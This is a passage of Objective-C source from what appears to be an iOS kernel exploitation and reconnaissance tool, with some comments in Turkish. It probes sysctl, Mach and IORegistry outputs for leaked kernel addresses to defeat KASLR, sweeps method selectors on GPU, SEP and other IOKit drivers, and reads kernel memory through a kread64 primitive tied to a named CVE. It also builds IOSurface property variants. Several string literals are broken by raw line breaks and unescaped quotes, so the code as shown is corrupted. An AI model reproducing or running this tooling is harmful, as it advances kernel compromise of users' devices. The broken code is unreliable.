        memset(rawBuf, kCanaryByte, sizeof(rawBuf));
        int ret = proc_pidinfo(selfPid, fl, 0, rawBuf, (int)sizeof(rawBuf));
        size_t retBytes = (ret > 0) ? (size_t)ret : 0;
        buffer_sanitization_stats_t st = analyze_buffer_sanitization(rawBuf, sizeof(rawBuf), retBytes);

        [out addObject:@{
            @"api": @"proc_pidinfo",
            @"flavor": @(fl),
            @"kr": (ret > 0) ? @"0x0" : [NSString stringWithFormat:@"errno:%d", errno],
            @"bytes": @((unsigned long)retBytes),
            @"sanitization": cstr_to_nsstring(st.sanitizationClass),
            @"all_zero": @(st.allZero),
            @"zeroed_tail": @((unsigned long)st.zeroedTailBytes),
            @"kva_cand": [NSString stringWithFormat:@"0x%llx", (unsigned long long)st.firstKvaCand],
            @"max_word": [NSString stringWithFormat:@"0x%llx", (unsigned long long)st.maxWord]
        }];
    }

    /* 5. vm_region_64 (VM_REGION_BASIC_INFO_64 & VM_REGION_EXTENDED_INFO) */
    {
        mach_vm_address_t addr = 0;
        mach_vm_size_t sz = 0;
        vm_region_extended_info_data_t extInfo;
        memset(&extInfo, kCanaryByte, sizeof(extInfo));
        mach_msg_type_number_t cnt = VM_REGION_EXTENDED_INFO_COUNT;
        mach_port_t objName = MACH_PORT_NULL;

        kern_return_t kr = krw_mach_vm_region(selfTask, &addr, &sz, VM_REGION_EXTENDED_INFO,
                                              (vm_region_info_t)&extInfo, &cnt, &objName);
        if (objName != MACH_PORT_NULL) mach_port_deallocate(selfTask, objName);
        size_t retBytes = (kr == KERN_SUCCESS) ? ((size_t)cnt * sizeof(natural_t)) : 0;
        buffer_sanitization_stats_t st = analyze_buffer_sanitization((const uint8_t *)&extInfo, sizeof(extInfo), retBytes);

        [out addObject:@{
            @"api": @"vm_region_extended_info",
            @"flavor": @(VM_REGION_EXTENDED_INFO),
            @"kr": [NSString stringWithFormat:@"0x%x", kr],
            @"bytes": @((unsigned long)retBytes),
            @"sanitization": cstr_to_nsstring(st.sanitizationClass),
            @"all_zero": @(st.allZero),
            @"zeroed_tail": @((unsigned long)st.zeroedTailBytes),
            @"kva_cand": [NSString stringWithFormat:@"0x%llx", (unsigned long long)st.firstKvaCand],
            @"max_word": [NSString stringWithFormat:@"0x%llx", (unsigned long long)addr]
        }];
    }

    if (selfHost != MACH_PORT_NULL) {
        mach_port_deallocate(selfTask, selfHost);
    }
    return out;
}

static void inspect_cf_value_for_masking(id val,
                                         NSString *keyPath,
                                         NSMutableArray<NSDictionary *> *findings,
                                         NSUInteger depth) {
    if (!val || depth > 5 || findings.count >= 64) return;

    if ([val isKindOfClass:[NSData class]]) {
        NSData *d = (NSData *)val;
        buffer_sanitization_stats_t st = analyze_buffer_sanitization((const uint8_t *)d.bytes, d.length, d.length);
        if (st.firstKvaCand != 0 || st.sentinelMasked || st.allZero) {
            [findings addObject:@{
                @"key": keyPath ?: @"<data>",
                @"type": @"NSData",
                @"len": @(d.length),
                @"sanitization": cstr_to_nsstring(st.sanitizationClass),
                @"kva_cand": [NSString stringWithFormat:@"0x%llx", (unsigned long long)st.firstKvaCand],
                @"max_word": [NSString stringWithFormat:@"0x%llx", (unsigned long long)st.maxWord]
            }];
        }
    } else if ([val isKindOfClass:[NSNumber class]]) {
        uint64_t u = [(NSNumber *)val unsignedLongLongValue];
        uint64_t kva = extract_kva_candidate(u);
        bool sentinel = (u == 0xFFFFFFFFFFFFFFFFULL ||
                         u == 0xDEADBEEFULL ||
                         (u & 0xFFFFFFFF00000000ULL) == 0xFEEDFACE00000000ULL);
        if (kva != 0 || sentinel) {
            [findings addObject:@{
                @"key": keyPath ?: @"<num>",
                @"type": @"NSNumber",
                @"len": @8,
                @"sanitization": kva != 0 ? @"POTENTIAL_KVA_CANDIDATE" : @"SENTINEL_OR_ADDRPERM_MASKED",
                @"kva_cand": [NSString stringWithFormat:@"0x%llx", (unsigned long long)kva],
                @"max_word": [NSString stringWithFormat:@"0x%llx", (unsigned long long)u]
            }];
        }
    } else if ([val isKindOfClass:[NSDictionary class]]) {
        NSDictionary *dict = (NSDictionary *)val;
        for (id k in dict) {
            NSString *childKey = [NSString stringWithFormat:@"%@.%@", keyPath ?: @"", k];
            inspect_cf_value_for_masking(dict[k], childKey, findings, depth + 1);
        }
    } else if ([val isKindOfClass:[NSArray class]]) {
        NSArray *arr = (NSArray *)val;
        NSUInteger lim = MIN((NSUInteger)16, arr.count);
        for (NSUInteger i = 0; i < lim; i++) {
            NSString *childKey = [NSString stringWithFormat:@"%@[%lu]", keyPath ?: @"", (unsigned long)i];
            inspect_cf_value_for_masking(arr[i], childKey, findings, depth + 1);
        }
    }
}

static NSArray<NSDictionary *> *scan_ioregistry_masking_and_zeroing(void) {
    NSArray<NSString *> *regServices = @[
        @"IOPlatformExpertDevice",
        @"AppleARMIODevice",
        @"AppleGen3DART",
        @"AppleT8110DART",
        @"IOSurfaceRoot",
        @"AGXAcceleratorG14",
        @"AGXAcceleratorG14P",
        @"AGXAcceleratorG15",
        @"AGXAccelerator",
        @"IOMobileFramebuffer",
        @"AppleAVE2Driver",
        @"AppleSEPManager",
        @"AppleSPU",
        @"IOHIDSystem",
        @"AppleUSBHostController"
    ];

    NSMutableArray<NSDictionary *> *findings = [NSMutableArray array];
    for (NSString *svcName in regServices) {
        io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching(svcName.UTF8String));
        if (!svc) continue;

        CFMutableDictionaryRef props = NULL;
        if (IORegistryEntryCreateCFProperties(svc, &props, kCFAllocatorDefault, 0) == KERN_SUCCESS && props) {
            NSDictionary *dict = (__bridge_transfer NSDictionary *)props;
            inspect_cf_value_for_masking(dict, svcName, findings, 0);
        }
        IOObjectRelease(svc);
    }
    return findings;
}

static void run_info_query_and_masking_audit(NSMutableDictionary *reportObj, NSMutableString *md) {
    NSArray<NSDictionary *> *sysctlRes = scan_all_sysctl_info_queries();
    NSArray<NSDictionary *> *machRes   = scan_mach_and_proc_info_queries();
    NSArray<NSDictionary *> *ioregRes  = scan_ioregistry_masking_and_zeroing();

    NSUInteger sysctlOk = 0, sysctlZeroed = 0, sysctlMasked = 0, sysctlKva = 0, sysctlGated = 0;
    for (NSDictionary *item in sysctlRes) {
        NSString *st = item[@"status"] ?: @"";
        NSString *san = item[@"sanitization"] ?: @"";
        if ([st isEqualToString:@"READ_OK"]) {
            sysctlOk++;
            if ([san hasPrefix:@"BZERO"]) sysctlZeroed++;
            if ([san isEqualToString:@"SENTINEL_OR_ADDRPERM_MASKED"]) sysctlMasked++;
            if ([san isEqualToString:@"POTENTIAL_KVA_CANDIDATE"]) sysctlKva++;
        } else if ([st isEqualToString:@"SANDBOX_OR_PERM_GATED"] || [st isEqualToString:@"ENOENT_HIDDEN"]) {
            sysctlGated++;
        }
    }

    NSUInteger machZeroed = 0, machMasked = 0, machKva = 0;
    for (NSDictionary *item in machRes) {
        NSString *san = item[@"sanitization"] ?: @"";
        if ([san hasPrefix:@"BZERO"]) machZeroed++;
        if ([san isEqualToString:@"SENTINEL_OR_ADDRPERM_MASKED"] ||
            [san isEqualToString:@"KEYED_OR_OBFUSCATED_IIN_OBJECT"]) machMasked++;
        if ([san isEqualToString:@"POTENTIAL_KVA_CANDIDATE"]) machKva++;
    }

    reportObj[@"info_query_audit"] = @{
        @"summary": @{
            @"sysctl_total": @(sysctlRes.count),
            @"sysctl_read_ok": @(sysctlOk),
            @"sysctl_gated_or_hidden": @(sysctlGated),
            @"sysctl_bzero": @(sysctlZeroed),
            @"sysctl_masked": @(sysctlMasked),
            @"sysctl_kva_cand": @(sysctlKva),
            @"mach_proc_total": @(machRes.count),
            @"mach_bzero": @(machZeroed),
            @"mach_masked_or_keyed": @(machMasked),
            @"mach_kva_cand": @(machKva),
            @"ioreg_masking_hits": @(ioregRes.count)
        },
        @"sysctl": sysctlRes,
        @"mach_and_proc": machRes,
        @"ioregistry_masking": ioregRes
    };

    [md appendString:@"
## Info Queries & Zeroing/Masking Audit (CVE-2026-132416 Surface)

"];
    [md appendFormat:@"- **sysctl**: total=%lu read_ok=%lu gated/hidden=%lu bzero=%lu masked=%lu kva_cand=%lu
",
     (unsigned long)sysctlRes.count, (unsigned long)sysctlOk, (unsigned long)sysctlGated,
     (unsigned long)sysctlZeroed, (unsigned long)sysctlMasked, (unsigned long)sysctlKva];
    [md appendFormat:@"- **Mach/Task/Host/Proc**: total=%lu bzero=%lu masked/keyed=%lu kva_cand=%lu
",
     (unsigned long)machRes.count, (unsigned long)machZeroed, (unsigned long)machMasked, (unsigned long)machKva];
    [md appendFormat:@"- **IORegistry Zero/Mask/KVA Hits**: %lu

", (unsigned long)ioregRes.count];

    [md appendString:@"| Source / Query | Status / Flavor | Sanitization Class | Bytes / TailZero | KVA Cand |
"];
    [md appendString:@"| --- | --- | --- | --- | --- |
"];

    for (NSDictionary *item in sysctlRes) {
        NSString *san = item[@"sanitization"] ?: @"";
        NSString *st = item[@"status"] ?: @"";
        if ([san isEqualToString:@"POTENTIAL_KVA_CANDIDATE"] ||
            [san isEqualToString:@"SENTINEL_OR_ADDRPERM_MASKED"] ||
            [san hasPrefix:@"BZERO"] ||
            [st isEqualToString:@"SANDBOX_OR_PERM_GATED"]) {
            [md appendFormat:@"| sysctl:`%@` | %@ (err=%@) | %@ | %@ / tail=%@ | `%@` |
",
             item[@"name"], st, item[@"errno"],
             san.length ? san : @"-",
             item[@"out_len"] ?: @0,
             item[@"zeroed_tail"] ?: @0,
             item[@"kva_cand"] ?: @"0x0"];
        }
    }

    for (NSDictionary *item in machRes) {
        [md appendFormat:@"| `%@` | flavor=%@ (%@) | %@ | %@ / tail=%@ | `%@` |
",
         item[@"api"], item[@"flavor"], item[@"kr"],
         item[@"sanitization"], item[@"bytes"], item[@"zeroed_tail"], item[@"kva_cand"]];
    }

    for (NSDictionary *item in ioregRes) {
        [md appendFormat:@"| ioreg:`%@` | %@ | %@ | len=%@ | `%@` |
",
         item[@"key"], item[@"type"], item[@"sanitization"], item[@"len"], item[@"kva_cand"]];
    }

    observer_log(@"[InfoQueryAudit] sysctl=%lu(ok=%lu,bzero=%lu,mask=%lu,kva=%lu) mach=%lu(kva=%lu) ioreg=%lu",
                 (unsigned long)sysctlRes.count, (unsigned long)sysctlOk,
                 (unsigned long)sysctlZeroed, (unsigned long)sysctlMasked, (unsigned long)sysctlKva,
                 (unsigned long)machRes.count, (unsigned long)machKva,
                 (unsigned long)ioregRes.count);
}
#endif

/* =========================================================================
 * ENJEKTE EDILEN MODUL: SurfaceAudit + Focused Diff (sel 0..64 & Registry)
 * ========================================================================= */
#if OBSERVER_SURFACE_AUDIT_ENABLED
static void collect_neighbor_classes(io_service_t svc, const io_name_t plane,
                                     NSMutableArray<NSString *> *outNames,
                                     BOOL parents, NSUInteger limit) {
    if (!svc || !outNames || outNames.count >= limit) return;
    io_iterator_t iter = 0;
    kern_return_t kr = parents
        ? IORegistryEntryGetParentIterator(svc, plane, &iter)
        : IORegistryEntryGetChildIterator(svc, plane, &iter);
    if (kr != KERN_SUCCESS || !iter) return;

    io_object_t entry = 0;
    while ((entry = IOIteratorNext(iter)) != 0 && outNames.count < limit) {
        io_name_t cls = {0};
        IOObjectGetClass(entry, cls);
        NSString *label = [NSString stringWithFormat:@"%@:%s",
                           parents ? @"P" : @"C", cls];
        if (![outNames containsObject:label]) {
            [outNames addObject:label];
        }
        IOObjectRelease(entry);
    }
    IOObjectRelease(iter);
}

static NSDictionary *probe_selector_shape_summary(io_connect_t conn) {
    uint32_t acceptedSels = 0;
    uint32_t badArgSels = 0;
    uint32_t gatedSels = 0;
    NSMutableArray *hits = [NSMutableArray array];

    for (uint32_t sel = 0; sel <= 16; sel++) {
        uint64_t scOut[2] = {0};
        uint32_t scCnt = 2;
        uint8_t stOut[64] = {0};
        size_t stSz = sizeof(stOut);
        kern_return_t kr = IOConnectCallMethod(conn, sel, NULL, 0, NULL, 0,
                                               scOut, &scCnt, stOut, &stSz);
        if (kr == KERN_SUCCESS) {
            acceptedSels++;
            if (hits.count < 8) [hits addObject:@(sel)];
        } else if (kr == (kern_return_t)0xe00002c2) {
            badArgSels++;
            if (hits.count < 8) [hits addObject:@(sel)];
        } else if (kr == (kern_return_t)0xe00002bc || kr == (kern_return_t)0xe00002e2) {
            gatedSels++;
        }
    }

    return @{
        @"accepted_sel0": @(acceptedSels),
        @"bad_arg_sels": @(badArgSels),
        @"gated_sels": @(gatedSels),
        @"sample_sels": hits
    };
}

#if OBSERVER_FOCUSED_DIFF_ENABLED
static NSDictionary *probe_selector_window_readonly(io_connect_t conn, uint32_t maxSel) {
    uint32_t okCnt = 0, badArgCnt = 0, gateCnt = 0, otherCnt = 0;
    NSMutableArray<NSDictionary *> *activeSels = [NSMutableArray array];

    for (uint32_t sel = 0; sel <= maxSel; sel++) {
        uint64_t scOut[2] = {0};
        uint32_t scCnt = 2;
        uint8_t stOut[32] = {0};
        size_t stSz = sizeof(stOut);
        kern_return_t kr = IOConnectCallMethod(conn, sel, NULL, 0, NULL, 0,
                                               scOut, &scCnt, stOut, &stSz);
        if (kr == KERN_SUCCESS) {
            okCnt++;
            if (activeSels.count < 12) {
                [activeSels addObject:@{
                    @"selector": @(sel),
                    @"inputSize": @0,
                    @"outputSize": @((unsigned long)stSz)
                }];
            }
        } else if (kr == (kern_return_t)0xe00002c2) {
            badArgCnt++;
        } else if (kr == (kern_return_t)0xe00002bc ||
                   kr == (kern_return_t)0xe00002bd ||
                   kr == (kern_return_t)0xe00002e2) {
            gateCnt++;
        } else {
            otherCnt++;
        }
    }

    return @{
        @"ok": @(okCnt),
        @"bad_arg": @(badArgCnt),
        @"gated": @(gateCnt),
        @"other": @(otherCnt),
        @"active_sample": activeSels
    };
}

static NSDictionary *inspect_registry_keys_summary(io_service_t svc) {
    CFMutableDictionaryRef props = NULL;
    if (IORegistryEntryCreateCFProperties(svc, &props, kCFAllocatorDefault, 0) != KERN_SUCCESS || !props) {
        return @{ @"key_count": @0, @"sample_keys": @[] };
    }
    NSDictionary *dict = (__bridge_transfer NSDictionary *)props;
    NSArray *allKeys = dict.allKeys ?: @[];
    NSUInteger limit = MIN((NSUInteger)8, allKeys.count);
    NSArray *sample = [allKeys subarrayWithRange:NSMakeRange(0, limit)];
    return @{
        @"key_count": @(allKeys.count),
        @"sample_keys": sample
    };
}

static void run_focused_selector_and_registry_diff(NSMutableDictionary *reportObj, NSMutableString *md) {
    NSArray<NSString *> *focusServices = @[ @"IOMobileFramebuffer", @"AppleJPEGDriver" ];
    NSMutableArray *focusResults = [NSMutableArray array];

    for (NSString *svcName in focusServices) {
        io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching(svcName.UTF8String));
        if (!svc) continue;

        NSMutableArray *typeMaps = [NSMutableArray array];
        for (uint32_t t = 0; t <= 4; t++) {
            io_connect_t conn = 0;
            kern_return_t okr = IOServiceOpen(svc, mach_task_self(), t, &conn);
            if (okr == KERN_SUCCESS && conn) {
                [typeMaps addObject:@{
                    @"type": @(t),
                    @"open_kr": @"0x0",
                    @"sel_0_64": probe_selector_window_readonly(conn, 64)
                }];
                IOServiceClose(conn);
            } else {
                [typeMaps addObject:@{
                    @"type": @(t),
                    @"open_kr": [NSString stringWithFormat:@"0x%x", okr]
                }];
            }
        }
        IOObjectRelease(svc);
        [focusResults addObject:@{ @"service": svcName, @"types": typeMaps }];
    }

    NSArray<NSString *> *diffServices = @[ @"AppleAVE2Driver", @"AppleSEPManager" ];
    NSMutableArray *regDiffs = [NSMutableArray array];
    for (NSString *svcName in diffServices) {
        io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching(svcName.UTF8String));
        if (!svc) continue;
        [regDiffs addObject:@{
            @"service": svcName,
            @"registry": inspect_registry_keys_summary(svc)
        }];
        IOObjectRelease(svc);
    }

    reportObj[@"focused_selector_maps"] = focusResults;
    reportObj[@"registry_gate_diffs"] = regDiffs;

    [md appendString:@"
## Focused Selector & Registry Diff

"];
    for (NSDictionary *entry in regDiffs) {
        NSDictionary *reg = entry[@"registry"];
        [md appendFormat:@"- **%@**: keys=%@ sample=%@
",
         entry[@"service"], reg[@"key_count"],
         [(NSArray *)reg[@"sample_keys"] componentsJoinedByString:@", "]];
    }
    for (NSDictionary *svcMap in focusResults) {
        for (NSDictionary *tm in svcMap[@"types"] ?: @[]) {
            NSDictionary *sw = tm[@"sel_0_64"];
            if (!sw) continue;

            NSArray<NSDictionary *> *samples = sw[@"active_sample"] ?: @[];
            NSMutableArray<NSString *> *sampleParts = [NSMutableArray array];
            for (NSDictionary *item in samples) {
                [sampleParts addObject:[NSString stringWithFormat:@"sel=%@(%@/%@)",
                                        item[@"selector"],
                                        item[@"inputSize"],
                                        item[@"outputSize"]]];
            }
            NSString *sampleStr = sampleParts.count > 0
                ? [sampleParts componentsJoinedByString:@", "]
                : @"-";

            [md appendFormat:@"- **%@** (t=%@): ok=%@ bad_arg=%@ gated=%@ other=%@ active=[%@]
",
             svcMap[@"service"], tm[@"type"],
             sw[@"ok"], sw[@"bad_arg"], sw[@"gated"], sw[@"other"], sampleStr];
        }
    }

    observer_log(@"[FocusedDiff] services=%lu reg_diffs=%lu",
                 (unsigned long)focusResults.count, (unsigned long)regDiffs.count);
}
#endif

static bool is_zero_kr_string(NSString *krStr) {
    if (![krStr isKindOfClass:[NSString class]]) return false;
    unsigned long long parsed = 0;
    NSScanner *scanner = [NSScanner scannerWithString:krStr];
    if ([scanner scanHexLongLong:&parsed] && scanner.isAtEnd) {
        return (parsed == 0ULL);
    }
    return [krStr isEqualToString:@"0x0"];
}

static void run_injected_surface_audit_and_report(void) {
    NSArray<NSString *> *targets = @[
        @"AGXAcceleratorG14", @"AGXAcceleratorG14P", @"AGXAcceleratorG15",
        @"AGXAccelerator", @"IOAccelerator", @"IOSurfaceRoot",
        @"IOMobileFramebuffer", @"AppleJPEGDriver", @"AppleAVE2Driver",
        @"AppleH13CamIn", @"IOHIDSystem", @"AppleSPU", @"AppleSEPManager",
        @"AppleUSBHostController", @"IOUSBHostDevice"
    ];

    NSMutableArray *serviceEntries = [NSMutableArray array];

    for (NSString *name in targets) {
        io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching(name.UTF8String));
        if (!svc) {
            [serviceEntries addObject:@{
                @"service": name,
                @"present": @NO,
                @"status": @"UNMAPPED_OR_ABSENT",
                @"prop_keys": @0,
                @"neighbors": @[],
                @"open_types": @[]
            }];
            continue;
        }

        CFMutableDictionaryRef props = NULL;
        CFIndex propKeys = 0;
        if (IORegistryEntryCreateCFProperties(svc, &props, kCFAllocatorDefault, 0) == KERN_SUCCESS && props) {
            propKeys = CFDictionaryGetCount(props);
            CFRelease(props);
        }

        NSMutableArray *neighbors = [NSMutableArray array];
        collect_neighbor_classes(svc, kIOServicePlane, neighbors, YES, 6);
        collect_neighbor_classes(svc, kIOServicePlane, neighbors, NO, 6);

        NSMutableArray *openTypes = [NSMutableArray array];
        NSString *bestStatus = @"PRESENT_NO_OPEN";

        for (uint32_t t = 0; t <= 4; t++) {
            io_connect_t c = 0;
            kern_return_t okr = IOServiceOpen(svc, mach_task_self(), t, &c);
            NSString *stStr = cstr_to_nsstring(classify_io_status(okr));
            NSDictionary *shapeInfo = @{};
            if (okr == KERN_SUCCESS && c) {
                shapeInfo = probe_selector_shape_summary(c);
                bestStatus = @"CONFIRMED_OPEN";
                IOServiceClose(c);
            } else if (okr == (kern_return_t)0xe00002bc && ![bestStatus isEqualToString:@"CONFIRMED_OPEN"]) {
                bestStatus = @"ENTITLEMENT_GATED";
            }
            [openTypes addObject:@{
                @"type": @(t),
                @"kr": [NSString stringWithFormat:@"0x%x", okr],
                @"status": stStr,
                @"shape": shapeInfo
            }];
        }

        IOObjectRelease(svc);

        [serviceEntries addObject:@{
            @"service": name,
            @"present": @YES,
            @"status": bestStatus,
            @"prop_keys": @(propKeys),
            @"neighbors": neighbors,
            @"open_types": openTypes
        }];
    }

    NSArray<NSString *> *envPaths = @[
        @"/var/mobile/Containers/Data/Application",
        @"/var/mobile/Library/Caches",
        @"/var/containers/Shared/SystemGroup",
        @"/private/preboot",
        @"/System/Library/Extensions",
        @"/System/Library/Frameworks/IOSurface.framework",
        @"/System/Library/Frameworks/Metal.framework"
    ];

    NSMutableArray *pathEntries = [NSMutableArray array];
    for (NSString *p in envPaths) {
        const char *cp = p.UTF8String;
        struct stat stBuf;
        memset(&stBuf, 0, sizeof(stBuf));
        int rOk = access(cp, R_OK);
        int rErr = (rOk != 0) ? errno : 0;
        int wOk = access(cp, W_OK);
        int wErr = (wOk != 0) ? errno : 0;
        int sOk = stat(cp, &stBuf);
        int sErr = (sOk != 0) ? errno : 0;

        [pathEntries addObject:@{
            @"path": p,
            @"r_ok": @(rOk == 0),
            @"r_errno": @(rErr),
            @"w_ok": @(wOk == 0),
            @"w_errno": @(wErr),
            @"stat_ok": @(sOk == 0),
            @"stat_errno": @(sErr),
            @"mode": [NSString stringWithFormat:@"0%o", (unsigned int)stBuf.st_mode]
        }];
    }

    NSString *ts = [NSString stringWithFormat:@"%.0f", [[NSDate date] timeIntervalSince1970]];
    NSString *docDir = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: NSTemporaryDirectory();
    ensure_documents_exposed_and_verified(docDir);

    NSString *jsonPath       = [docDir stringByAppendingPathComponent:[NSString stringWithFormat:@"surface_audit_%@.json", ts]];
    NSString *mdPath         = [docDir stringByAppendingPathComponent:[NSString stringWithFormat:@"surface_audit_%@.md", ts]];
    NSString *latestJsonPath = [docDir stringByAppendingPathComponent:@"SurfaceAudit_Latest.json"];
    NSString *latestMdPath   = [docDir stringByAppendingPathComponent:@"SurfaceAudit_Latest.md"];

    NSMutableDictionary *reportObj = [@{
        @"timestamp": ts,
        @"mode": @"read_only_observer_worse_query",
        @"kbase": @(gKernelBase),
        @"gpu_va": @(krw_get_agx_va()),
        @"gpu_span": @(gAgxSpan),
        @"services": serviceEntries,
        @"paths": pathEntries
    } mutableCopy];

    if (recordCount > 0) {
        NSMutableArray *gpuCandidates = [NSMutableArray array];
        for (int i = 0; i < recordCount; i++) {
            [gpuCandidates addObject:@{
                @"tag": records[i].variantName ? [NSString stringWithUTF8String:records[i].variantName] : @"unknown",
                @"ga": @(records[i].ga),
                @"span": @(records[i].span),
                @"gaValid": @(records[i].gaValid)
            }];
        }
        reportObj[@"gpuva_candidates"] = gpuCandidates;
    }

    NSMutableString *md = [NSMutableString stringWithFormat:
        @"# Surface & Neighbor Audit Report

"
        "- Timestamp: %@
"
        "- GPU VA: `0x%llx` | Span: `0x%llx` | KBase: `0x%llx`

"
        "## IOKit Services & Neighbors

"
        "| Service | Present | Status | Prop Keys | Neighbors |
"
        "| --- | --- | --- | --- | --- |
",
        ts,
        (unsigned long long)krw_get_agx_va(),
        (unsigned long long)gAgxSpan,
        (unsigned long long)gKernelBase];

    NSUInteger confirmedCount = 0;
    NSUInteger gatedCount = 0;
    NSUInteger absentCount = 0;

    for (NSDictionary *entry in serviceEntries) {
        NSString *st = entry[@"status"] ?: @"";
        if ([st isEqualToString:@"CONFIRMED_OPEN"]) confirmedCount++;
        else if ([st isEqualToString:@"ENTITLEMENT_GATED"]) gatedCount++;
        else absentCount++;

        NSArray *nbrs = entry[@"neighbors"] ?: @[];
        NSString *nbrJoined = (nbrs.count > 0) ? [nbrs componentsJoinedByString:@", "] : @"-";
        [md appendFormat:@"| %@ | %@ | %@ | %@ | %@ |
",
         entry[@"service"],
         [entry[@"present"] boolValue] ? @"yes" : @"no",
         st,
         entry[@"prop_keys"],
         nbrJoined];
    }

    [md appendString:@"
## Sandbox & Environment Paths

| Path | R | W | stat | mode |
| --- | --- | --- | --- | --- |
"];
    for (NSDictionary *p in pathEntries) {
        [md appendFormat:@"| %@ | %d | %d | %d | %@ |
",
         p[@"path"],
         [p[@"r_ok"] boolValue] ? 1 : 0,
         [p[@"w_ok"] boolValue] ? 1 : 0,
         [p[@"stat_ok"] boolValue] ? 1 : 0,
         p[@"mode"]];
    }

#if OBSERVER_FOCUSED_DIFF_ENABLED
    run_focused_selector_and_registry_diff(reportObj, md);
#endif

#if OBSERVER_INFO_QUERY_AUDIT_ENABLED
    run_info_query_and_masking_audit(reportObj, md);
#endif

    NSError *jsonErr = nil;
    NSData *jsonData = [NSJSONSerialization dataWithJSONObject:reportObj
                                                       options:NSJSONWritingPrettyPrinted
                                                         error:&jsonErr];
    if (jsonData && [jsonData writeToFile:jsonPath atomically:YES]) {
        [jsonData writeToFile:latestJsonPath atomically:YES];
        strlcpy(gLastAuditJsonPath, jsonPath.UTF8String, sizeof(gLastAuditJsonPath));
    }

    if ([md writeToFile:mdPath atomically:YES encoding:NSUTF8StringEncoding error:nil]) {
        [md writeToFile:latestMdPath atomically:YES encoding:NSUTF8StringEncoding error:nil];
        strlcpy(gLastAuditMdPath, mdPath.UTF8String, sizeof(gLastAuditMdPath));
    }

    NSMutableArray<NSString *> *confirmedSummaries = [NSMutableArray array];
    for (NSDictionary *entry in serviceEntries) {
        if (![entry[@"status"] isEqualToString:@"CONFIRMED_OPEN"]) continue;

        NSMutableArray<NSString *> *okTypes = [NSMutableArray array];
        for (NSDictionary *ot in entry[@"open_types"] ?: @[]) {
            if (is_zero_kr_string(ot[@"kr"])) {
                [okTypes addObject:[NSString stringWithFormat:@"t=%@", ot[@"type"]]];
            }
        }

        NSArray *nbrs = entry[@"neighbors"] ?: @[];
        NSString *nbrPreview = (nbrs.count > 0)
            ? [[nbrs subarrayWithRange:NSMakeRange(0, MIN((NSUInteger)3, nbrs.count))] componentsJoinedByString:@"/"]
            : @"-";

        [confirmedSummaries addObject:[NSString stringWithFormat:@"%@(%@,%@)",
                                      entry[@"service"],
                                      okTypes.count ? [okTypes componentsJoinedByString:@"|"] : @"none",
                                      nbrPreview]];
    }

    observer_log(@"[SurfaceAudit/Confirmed] %@",
                 confirmedSummaries.count ? [confirmedSummaries componentsJoinedByString:@"; "] : @"none");

    observer_log(@"[SurfaceAudit] confirmed=%lu gated=%lu absent/other=%lu json=%@ md=%@",
                 (unsigned long)confirmedCount,
                 (unsigned long)gatedCount,
                 (unsigned long)absentCount,
                 jsonPath,
                 mdPath);

#if OBSERVER_AUTO_PRESENT_SHARE_SHEET
    krw_share_last_audit_files();
#endif
}
#endif

static void audit_candidate_addresses(void) {
    size_t count = sizeof(kCandidateAddrs) / sizeof(kCandidateAddrs[0]);
    for (size_t i = 0; i < count; i++) {
        observer_addr_candidate_t item = kCandidateAddrs[i];
        bool validRange = verify_kernel_va_range(item.addr);
        bool policyOk = pp_validate_kernel_address(item.addr);

        if (gCustomProvider != NULL && gCustomProvider->kread64 != NULL && policyOk && pp_acquire_execution_lock()) {
            uint64_t word = gCustomProvider->kread64(item.addr);
            pp_release_execution_lock();
            observer_log(@"[AddrAudit:%s] %s addr=0x%llx range=%d policy=%d val=0x%llx",
                         item.tag, item.cve_or_area, (unsigned long long)item.addr,
                         validRange ? 1 : 0, policyOk ? 1 : 0, (unsigned long long)word);
        } else {
            observer_log(@"[AddrAudit:%s] %s addr=0x%llx range=%d policy=%d (kread64_pasif)",
                         item.tag, item.cve_or_area, (unsigned long long)item.addr,
                         validRange ? 1 : 0, policyOk ? 1 : 0);
        }
    }
}

static NSString *normal_xml(void) {
    return @"<?xml version="1.0" encoding="UTF-8"?>
"
           "<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "
           ""http://www.apple.com/DTDs/PropertyList-1.0.dtd">
"
           "<plist version="1.0"><dict>"
           "<key>IOSurfaceWidth</key><integer>64</integer>"
           "<key>IOSurfaceHeight</key><integer>64</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "</dict></plist>
";
}

typedef struct {
    const char *tag;
    int64_t width;
    int64_t height;
    int64_t bpe;
    int64_t bytesPerRow;
    int64_t pixelFormat;
} surface_variant_t;

static NSString *build_surface_xml_variant(surface_variant_t v, int variantMode) {
    if (variantMode == 0) {
        if (v.bytesPerRow > 0) {
            return [NSString stringWithFormat:
                    @"<?xml version="1.0" encoding="UTF-8"?>
"
                    "<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "
                    ""http://www.apple.com/DTDs/PropertyList-1.0.dtd">
"
                    "<plist version="1.0"><dict>"
                    "<key>IOSurfaceWidth</key><integer>%lld</integer>"
                    "<key>IOSurfaceHeight</key><integer>%lld</integer>"
                    "<key>IOSurfaceBytesPerElement</key><integer>%lld</integer>"
                    "<key>IOSurfacePixelFormat</key><integer>%lld</integer>"
                    "<key>IOSurfaceBytesPerRow</key><integer>%lld</integer>"
                    "</dict></plist>
",
                    (long long)v.width, (long long)v.height,
                    (long long)v.bpe, (long long)v.pixelFormat, (long long)v.bytesPerRow];
        }
        return [NSString stringWithFormat:
                @"<?xml version="1.0" encoding="UTF-8"?>
"
                "<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "
                ""http://www.apple.com/DTDs/PropertyList-1.0.dtd">
"
                "<plist version="1.0"><dict>"
                "<key>IOSurfaceWidth</key><integer>%lld</integer>"
                "<key>IOSurfaceHeight</key><integer>%lld</integer>"
                "<key>IOSurfaceBytesPerElement</key><integer>%lld</integer>"
                "<key>IOSurfacePixelFormat</key><integer>%lld</integer>"
                "</dict></plist>
",
                (long long)v.width, (long long)v.height,
                (long long)v.bpe, (long long)v.pixelFormat];
    }
    return normal_xml();
}

typedef struct {
    const char *label;
    int64_t width;
    int64_t height;
    int64_t bpe;
    int64_t bpr;
    int64_t pixelFormat;
} surface_matrix_spec_t;

static NSString *build_matrix_surface_xml(surface_matrix_spec_t spec) {
    if (spec.bpr > 0) {
